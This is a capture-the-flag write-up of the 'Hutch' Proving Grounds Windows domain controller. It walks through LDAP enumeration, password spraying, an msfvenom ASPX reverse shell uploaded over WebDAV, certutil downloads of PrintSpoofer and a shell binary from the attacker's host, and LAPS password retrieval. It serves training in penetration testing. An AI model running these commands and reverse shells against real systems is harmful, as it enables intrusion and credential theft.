# Hutch

## Initial access

Ran `autorecon` to enumerate the target:

```
sudo autorecon 192.168.178.122
```

Open ports discovered:

- **53** (TCP & UDP) — DNS
- **80** — HTTP (Microsoft IIS httpd 10.0)
- **88** (TCP & UDP) — Kerberos (Microsoft Windows Kerberos)
- **123** (UDP)
- **135** — MSRPC (Microsoft Windows RPC)
  - `192.168.178.122 is 64-bit`
- **139** — NetBIOS SSN (Microsoft Windows netbios-ssn)
  ```
  [*] Enumerating via unauthenticated SMB session on 445/tcp
  [+] Found domain information via SMB
  NetBIOS computer name: HUTCHDC
  NetBIOS domain name: HUTCH
  DNS domain: hutch.offsec
  FQDN: hutchdc.hutch.offsec
  Derived membership: domain member
  Derived domain: HUTCH
  ```
  - `Server allows authentication via username '' and password ''`
    - `Found 0 share(s) for user '' with password '', try a different user`
  - `Could not establish guest session: STATUS_LOGON_FAILURE`
- **389** — LDAP (Microsoft Windows Active Directory LDAP)
- **445** — SMB
- **464** — Kerberos (kpasswd5)
- **593** — RPC
- **636**
- **3268** — LDAP
- **3269**
- **5985** — WinRM
- **9389**
- **49666**
- **49668**
- **49673**
- **49674**
- **49676**
- **49692**
- **49771**

Ran `nmap` again with different flags:

```
nmap -sVC -p- -v -T4 -sT --open 192.168.178.122
PORT      STATE SERVICE       VERSION
53/tcp    open  domain        Simple DNS Plus
80/tcp    open  http          Microsoft IIS httpd 10.0
| http-methods:
|   Supported Methods: OPTIONS TRACE GET HEAD POST COPY PROPFIND DELETE MOVE PROPPATCH MKCOL LOCK UNLOCK PUT
|_  Potentially risky methods: TRACE COPY PROPFIND DELETE MOVE PROPPATCH MKCOL LOCK UNLOCK PUT
|_http-server-header: Microsoft-IIS/10.0
| http-webdav-scan:
|   Public Options: OPTIONS, TRACE, GET, HEAD, POST, PROPFIND, PROPPATCH, MKCOL, PUT, DELETE, COPY, MOVE, LOCK, UNLOCK
|   Allowed Methods: OPTIONS, TRACE, GET, HEAD, POST, COPY, PROPFIND, DELETE, MOVE, PROPPATCH, MKCOL, LOCK, UNLOCK
|   WebDAV type: Unknown
|   Server Date: Mon, 28 Dec 2026 12:00:18 GMT
|_  Server Type: Microsoft-IIS/10.0
|_http-title: IIS Windows Server
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-12-28 11:59:30Z)
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp   open  ldap          Microsoft Windows Active Directory LDAP (Domain: hutch.offsec, Site: Default-First-Site-Name)
445/tcp   open  microsoft-ds?
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp   open  tcpwrapped
3268/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: hutch.offsec, Site: Default-First-Site-Name)
3269/tcp  open  tcpwrapped
5985/tcp  open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-title: Not Found
|_http-server-header: Microsoft-HTTPAPI/2.0
9389/tcp  open  mc-nmf        .NET Message Framing
49666/tcp open  msrpc         Microsoft Windows RPC
49668/tcp open  msrpc         Microsoft Windows RPC
49673/tcp open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
49674/tcp open  msrpc         Microsoft Windows RPC
49676/tcp open  msrpc         Microsoft Windows RPC
49692/tcp open  msrpc         Microsoft Windows RPC
49771/tcp open  msrpc         Microsoft Windows RPC
Service Info: Host: HUTCHDC; OS: Windows; CPE: cpe:/o:microsoft:windows
```

- HTTP seems to be running WebDAV

Enumerated LDAP using anonymous credentials:

```
nxc ldap 192.168.178.122 -u '' -p '' --users
LDAP        192.168.178.122 389    HUTCHDC          [*] Windows 10 / Server 2019 Build 17763 (name:HUTCHDC) (domain:hutch.offsec) (signing:None) (channel binding:No TLS cert)
LDAP        192.168.178.122 389    HUTCHDC          [+] hutch.offsec\:
LDAP        192.168.178.122 389    HUTCHDC          [*] Enumerated 14 domain users: hutch.offsec
LDAP        192.168.178.122 389    HUTCHDC          -Username-                    -Last PW Set-       -BadPW-  -Description-
LDAP        192.168.178.122 389    HUTCHDC          Guest                         <never>             0        Built-in account for guest access to the computer/domain
LDAP        192.168.178.122 389    HUTCHDC          rplacidi                      2020-11-04 00:35:05 0
LDAP        192.168.178.122 389    HUTCHDC          opatry                        2020-11-04 00:35:05 0
LDAP        192.168.178.122 389    HUTCHDC          ltaunton                      2020-11-04 00:35:05 0
LDAP        192.168.178.122 389    HUTCHDC          acostello                     2020-11-04 00:35:05 0
LDAP        192.168.178.122 389    HUTCHDC          jsparwell                     2020-11-04 00:35:05 0
LDAP        192.168.178.122 389    HUTCHDC          oknee                         2020-11-04 00:35:05 0
LDAP        192.168.178.122 389    HUTCHDC          jmckendry                     2020-11-04 00:35:05 0
LDAP        192.168.178.122 389    HUTCHDC          avictoria                     2020-11-04 00:35:05 0
LDAP        192.168.178.122 389    HUTCHDC          jfrarey                       2020-11-04 00:35:05 0
LDAP        192.168.178.122 389    HUTCHDC          eaburrow                      2020-11-04 00:35:05 0
LDAP        192.168.178.122 389    HUTCHDC          cluddy                        2020-11-04 00:35:05 0
LDAP        192.168.178.122 389    HUTCHDC          agitthouse                    2020-11-04 00:35:05 0
LDAP        192.168.178.122 389    HUTCHDC          fmcsorley                     2020-11-04 00:35:05 0        Password set to CrabSharkJellyfish192 at user's request. Please change on next login.
```

Collated the enumerated users and the discovered password into a credential spray list:

```
nano creds.txt
rplacidi:
opatry:
ltaunton:
acostello:
jsparwell:
oknee:
jmckendry:
avictoria:
jfrarey:
eaburrow:
cluddy:
agitthouse:
fmcsorley:
:CrabSharkJellyfish192
```

Performed credential spraying:

```
echo "all" | credspray -t 192.168.178.122 -c creds.txt
...
SMB         192.168.178.122 445    HUTCHDC          [+] hutch.offsec\fmcsorley:CrabSharkJellyfish192
LDAP        192.168.178.122 389    HUTCHDC          [+] hutch.offsec\fmcsorley:CrabSharkJellyfish192
RPC         192.168.178.122 135    HUTCHDC          [+] hutch.offsec\fmcsorley:CrabSharkJellyfish192
```

- Confirmed credentials: `fmcsorley:CrabSharkJellyfish192`
- No potential access vectors here

Enumerated SMB shares:

```
netexec smb 192.168.178.122 -u 'fmcsorley' -p 'CrabSharkJellyfish192' --shares
SMB         192.168.178.122 445    HUTCHDC          [*] Windows 10 / Server 2019 Build 17763 x64 (name:HUTCHDC) (domain:hutch.offsec) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         192.168.178.122 445    HUTCHDC          [+] hutch.offsec\fmcsorley:CrabSharkJellyfish192
SMB         192.168.178.122 445    HUTCHDC          [*] Enumerated shares
SMB         192.168.178.122 445    HUTCHDC          Share           Permissions     Remark
SMB         192.168.178.122 445    HUTCHDC          -----           -----------     ------
SMB         192.168.178.122 445    HUTCHDC          ADMIN$                          Remote Admin
SMB         192.168.178.122 445    HUTCHDC          C$                              Default share
SMB         192.168.178.122 445    HUTCHDC          IPC$            READ            Remote IPC
SMB         192.168.178.122 445    HUTCHDC          NETLOGON        READ            Logon server share
SMB         192.168.178.122 445    HUTCHDC          SYSVOL          READ            Logon server share
```

- Only has access to default shares

Checked for AS-REP roasting and Kerberoastable users:

```
faketime "$(ntpdate -q 192.168.178.122 | cut -d ' ' -f 1,2)" netexec ldap 192.168.178.122 -u fmcsorley -p 'CrabSharkJellyfish192' --asreproast asrep_hash.txt --kerberoasting kerb_hash.txt --dns-server 192.168.178.122
LDAP        192.168.178.122 389    HUTCHDC          [*] Windows 10 / Server 2019 Build 17763 (name:HUTCHDC) (domain:hutch.offsec) (signing:None) (channel binding:No TLS cert)
LDAP        192.168.178.122 389    HUTCHDC          [+] hutch.offsec\fmcsorley:CrabSharkJellyfish192
LDAP        192.168.178.122 389    HUTCHDC          No entries found!
LDAP        192.168.178.122 389    HUTCHDC          [*] Skipping disabled account: krbtgt
LDAP        192.168.178.122 389    HUTCHDC          [*] Total of records returned 0
```

- No roastable users

Performed WebDAV penetration testing (following https://hacktricks.wiki/en/network-services-pentesting/pentesting-web/put-method-webdav.html#davtest):

```
davtest -auth fmcsorley:CrabSharkJellyfish192 -sendbd auto -url http://192.168.178.122
********************************************************
 Testing DAV connection
OPEN    SUCCEED:    http://192.168.178.122
********************************************************
NOTE  Random string for this session: Mr8YT1qBJ
********************************************************
 Creating directory
MKCOL    SUCCEED:    Created http://192.168.178.122/DavTestDir_Mr8YT1qBJ
********************************************************
 Sending test files
PUT  jsp  SUCCEED:  http://192.168.178.122/DavTestDir_Mr8YT1qBJ/davtest_Mr8YT1qBJ.jsp
PUT  php  SUCCEED:  http://192.168.178.122/DavTestDir_Mr8YT1qBJ/davtest_Mr8YT1qBJ.php
PUT  asp  SUCCEED:  http://192.168.178.122/DavTestDir_Mr8YT1qBJ/davtest_Mr8YT1qBJ.asp
PUT  cgi  SUCCEED:  http://192.168.178.122/DavTestDir_Mr8YT1qBJ/davtest_Mr8YT1qBJ.cgi
PUT  txt  SUCCEED:  http://192.168.178.122/DavTestDir_Mr8YT1qBJ/davtest_Mr8YT1qBJ.txt
PUT  jhtml  SUCCEED:  http://192.168.178.122/DavTestDir_Mr8YT1qBJ/davtest_Mr8YT1qBJ.jhtml
PUT  cfm  SUCCEED:  http://192.168.178.122/DavTestDir_Mr8YT1qBJ/davtest_Mr8YT1qBJ.cfm
PUT  shtml  SUCCEED:  http://192.168.178.122/DavTestDir_Mr8YT1qBJ/davtest_Mr8YT1qBJ.shtml
PUT  aspx  SUCCEED:  http://192.168.178.122/DavTestDir_Mr8YT1qBJ/davtest_Mr8YT1qBJ.aspx
PUT  pl  SUCCEED:  http://192.168.178.122/DavTestDir_Mr8YT1qBJ/davtest_Mr8YT1qBJ.pl
PUT  html  SUCCEED:  http://192.168.178.122/DavTestDir_Mr8YT1qBJ/davtest_Mr8YT1qBJ.html
********************************************************
 Checking for test file execution
EXEC  jsp  FAIL
EXEC  php  FAIL
EXEC  asp  SUCCEED:  http://192.168.178.122/DavTestDir_Mr8YT1qBJ/davtest_Mr8YT1qBJ.asp
EXEC  asp  FAIL
EXEC  cgi  FAIL
EXEC  txt  SUCCEED:  http://192.168.178.122/DavTestDir_Mr8YT1qBJ/davtest_Mr8YT1qBJ.txt
EXEC  txt  FAIL
EXEC  jhtml  FAIL
EXEC  cfm  FAIL
EXEC  shtml  FAIL
EXEC  aspx  SUCCEED:  http://192.168.178.122/DavTestDir_Mr8YT1qBJ/davtest_Mr8YT1qBJ.aspx
EXEC  aspx  FAIL
EXEC  pl  FAIL
EXEC  html  SUCCEED:  http://192.168.178.122/DavTestDir_Mr8YT1qBJ/davtest_Mr8YT1qBJ.html
EXEC  html  FAIL
********************************************************
 Sending backdoors

********************************************************
/usr/bin/davtest Summary:
Created: http://192.168.178.122/DavTestDir_Mr8YT1qBJ
PUT File: http://192.168.178.122/DavTestDir_Mr8YT1qBJ/davtest_Mr8YT1qBJ.jsp
PUT File: http://192.168.178.122/DavTestDir_Mr8YT1qBJ/davtest_Mr8YT1qBJ.php
PUT File: http://192.168.178.122/DavTestDir_Mr8YT1qBJ/davtest_Mr8YT1qBJ.asp
PUT File: http://192.168.178.122/DavTestDir_Mr8YT1qBJ/davtest_Mr8YT1qBJ.cgi
PUT File: http://192.168.178.122/DavTestDir_Mr8YT1qBJ/davtest_Mr8YT1qBJ.txt
PUT File: http://192.168.178.122/DavTestDir_Mr8YT1qBJ/davtest_Mr8YT1qBJ.jhtml
PUT File: http://192.168.178.122/DavTestDir_Mr8YT1qBJ/davtest_Mr8YT1qBJ.cfm
PUT File: http://192.168.178.122/DavTestDir_Mr8YT1qBJ/davtest_Mr8YT1qBJ.shtml
PUT File: http://192.168.178.122/DavTestDir_Mr8YT1qBJ/davtest_Mr8YT1qBJ.aspx
PUT File: http://192.168.178.122/DavTestDir_Mr8YT1qBJ/davtest_Mr8YT1qBJ.pl
PUT File: http://192.168.178.122/DavTestDir_Mr8YT1qBJ/davtest_Mr8YT1qBJ.html
Executes: http://192.168.178.122/DavTestDir_Mr8YT1qBJ/davtest_Mr8YT1qBJ.asp
Executes: http://192.168.178.122/DavTestDir_Mr8YT1qBJ/davtest_Mr8YT1qBJ.txt
Executes: http://192.168.178.122/DavTestDir_Mr8YT1qBJ/davtest_Mr8YT1qBJ.aspx
Executes: http://192.168.178.122/DavTestDir_Mr8YT1qBJ/davtest_Mr8YT1qBJ.html
```

- Able to upload and execute ASPX files

Generated an ASPX reverse shell:

```
msfvenom -p windows/x64/shell_reverse_tcp LHOST=192.168.45.208 LPORT=4444 -f aspx -o rev_shell.aspx
```

Uploaded the ASPX reverse shell through WebDAV (following https://akashtech.medium.com/webdav-penetration-testing-enumeration-file-upload-testing-reverse-shell-demonstration-on-9b503a5dab56):

```
cadaver http://192.168.178.122
Authentication required for 192.168.178.122 on server `192.168.178.122':
Username: fmcsorley
Password: CrabSharkJellyfish192

dav:/> put rev_shell.aspx
Uploading rev_shell.aspx to `/rev_shell.aspx':
Progress: [=============================>] 100.0% of 3422 bytes succeeded.
```

Browsed to `http://192.168.178.122/rev_shell.aspx` and caught the reverse shell with `penelope`:

```
c:\windows\system32\inetsrv>whoami
iis apppool\defaultapppool
```

Retrieved the `local.txt` flag:

```
c:\windows\system32\inetsrv>dir C:\ /s /b | findstr local.txt
C:\Users\fmcsorley\Desktop\local.txt

c:\windows\system32\inetsrv>type C:\Users\fmcsorley\Desktop\local.txt
29dc24013dd91d2d0513e121bf2ae268
```

## Privilege escalation

Checked the current user privileges:

```
c:\windows\system32\inetsrv>whoami /priv

PRIVILEGES INFORMATION
----------------------

Privilege Name                Description                               State
============================= ========================================= ========
SeAssignPrimaryTokenPrivilege Replace a process level token             Disabled
SeIncreaseQuotaPrivilege      Adjust memory quotas for a process        Disabled
SeMachineAccountPrivilege     Add workstations to domain                Disabled
SeAuditPrivilege              Generate security audits                  Disabled
SeChangeNotifyPrivilege       Bypass traverse checking                  Enabled
SeImpersonatePrivilege        Impersonate a client after authentication Enabled
SeCreateGlobalPrivilege       Create global objects                     Enabled
SeIncreaseWorkingSetPrivilege Increase a process working set            Disabled
```

Used `PrintSpoofer` to escalate privileges and caught the reverse shell with `penelope`:

```
c:\windows\system32\inetsrv>cd C:\Windows\Tasks
cd C:\Windows\Tasks

certutil -urlcache -split -f http://192.168.45.208:9001/windows/privesc/PrintSpoofer64.exe PrintSpoofer.exe
certutil -urlcache -split -f http://192.168.45.208:9001/windows/shells/rev_shell64.exe rev_shell.exe

GodPotato.exe -cmd "rev_shell.exe"

C:\Windows\Tasks>PrintSpoofer.exe -c "rev_shell.exe"

# penelope
C:\Windows\system32>whoami
hutch\hutchdc$
```

Retrieved the `proof.txt` flag:

```
C:\Windows\system32>cd C:\Users\Administrator\Desktop
C:\Users\Administrator\Desktop>type proof.txt
057e5b81e3718f46963204fe72f87a26
```

### Alternative Privilege Escalation — LAPS password retrieval

BloodHound identified a shortest path to domain admin from the compromised `fmcsorley` account. Because the target is a domain controller, the LAPS password is effectively the domain admin password. The LAPS password was retrieved with netexec's LAPS module and used to authenticate over WinRM for an admin shell.

```
nxc ldap 192.168.178.122 -u fmcsorley -p 'CrabSharkJellyfish192' --kdcHost 192.168.178.122 -M laps
```

Credit: [dsec — Hutch (PG)](https://dsec.blog/hutch-pg)
